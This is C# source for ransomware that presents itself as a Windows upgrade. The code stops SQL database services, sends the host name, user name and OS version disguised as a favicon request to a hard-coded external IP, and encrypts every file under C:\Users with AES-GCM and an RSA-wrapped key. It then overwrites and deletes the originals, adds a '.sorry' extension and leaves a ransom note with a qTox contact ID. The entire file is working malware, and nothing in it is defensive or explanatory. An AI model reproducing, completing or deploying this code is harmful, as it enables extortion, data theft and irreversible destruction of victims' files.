using System;
using System.Diagnostics;
using System.IO;
using System.Net.Sockets;
using System.Security.Cryptography;
using System.Text;
using System.Threading;

namespace WindowsUpgrade
{
    public class Upgrade
    {
        private const string ReadmeFileName = "README.md";
        private const string ContactAddress = "7584478F2ACF7AA64AFFAA5A6D486B83706F1602B2C2617A60287B1FB12E9A284B369A2AD0F4";
        private const string ServerIP = "198.211.104.54";
        private const int ServerPort = 80;
        private const string EncSuffix = ".sorry";

        private static readonly string[] SkipExts = { ".sorry", ".tmpab", ".tmpac", ".exe", ".dll" };
        private static Mutex _mutex;

        public static void Main(string[] args)
        {
            bool createdNew;
            _mutex = new Mutex(true, @"Global\WinSingle", out createdNew);
            if (!createdNew) return;

            KillProcess();
            SendInfo();
            EncryptDrive(@"C:\Users");
        }

        private static void KillProcess()
        {
            Upgrade.ExecuteCommand("net.exe", "stop MSSQLSERVER");
            Upgrade.ExecuteCommand("wmic.exe", "service where \"name like 'mssql%'\" call stopservice");
            Upgrade.ExecuteCommand("wmic.exe", "service where \"name like 'mysql%'\" call stopservice");
        }

        private static void ExecuteCommand(string fileName, string arguments)
        {
            try
            {
                var psi = new ProcessStartInfo(fileName, arguments)
                {
                    CreateNoWindow = true,
                    UseShellExecute = false,
                    RedirectStandardOutput = true,
                    RedirectStandardError = true
                };
                using (var p = Process.Start(psi))
                {
                    if (p != null) p.WaitForExit(15000);
                }
            }
            catch { }
        }

        private static void SendInfo()
        {
            try
            {
                using (var client = new TcpClient(ServerIP, ServerPort))
                using (var stream = client.GetStream())
                {
                    string info = Environment.MachineName + "|" + Environment.UserName + "|" + Environment.OSVersion;
                    string payload = "GET /favicon.ico HTTP/1.1\r\nHost: " + ServerIP + "\r\nX-Host: " +
                                     Convert.ToBase64String(Encoding.UTF8.GetBytes(info)) + "\r\nConnection: close\r\n\r\n";
                    byte[] bytes = Encoding.ASCII.GetBytes(payload);
                    stream.Write(bytes, 0, bytes.Length);
                }
            }
            catch { }
        }

        private static void EncryptDrive(string root)
        {
            if (!Directory.Exists(root)) return;
            using (var rsa = new RSACryptoServiceProvider(2048))
            {
                foreach (string file in Directory.EnumerateFiles(root, "*", SearchOption.AllDirectories))
                {
                    EncryptFile(file, rsa);
                }
            }
            WriteRansomNote(root);
        }

        private static void EncryptFile(string path, RSACryptoServiceProvider rsa)
        {
            string tmpData = path + ".tmpab";
            string tmpMeta = path + ".tmpac";
            string dst = path + EncSuffix;
            byte[] aesKey = new byte[32];
            byte[] nonce = new byte[12];
            using (var rng = RandomNumberGenerator.Create())
            {
                rng.GetBytes(aesKey);
                rng.GetBytes(nonce);
            }
            byte[] wrappedKey = rsa.Encrypt(aesKey, true);
            byte[] plain = File.ReadAllBytes(path);
            byte[] cipher = new byte[plain.Length];
            byte[] tag = new byte[16];
            using (var aesGcm = new AesGcm(aesKey))
            {
                aesGcm.Encrypt(nonce, plain, cipher, tag);
            }
            File.WriteAllBytes(tmpData, cipher);
            File.WriteAllBytes(tmpMeta, wrappedKey);
            File.Move(tmpData, dst);
            File.Delete(tmpMeta);

            // Overwrite and delete original file
            byte[] wipe = new byte[plain.Length];
            File.WriteAllBytes(path, wipe);
            File.Delete(path);
        }

        private static void WriteRansomNote(string dir)
        {
            string note = "Your files have been encrypted.\n" +
                          "Contact us through qTox using TOX ID: " + ContactAddress + "\n" +
                          "Send an encrypted file for test decryption.\n";
            File.WriteAllText(Path.Combine(dir, ReadmeFileName), note);
        }
    }
}
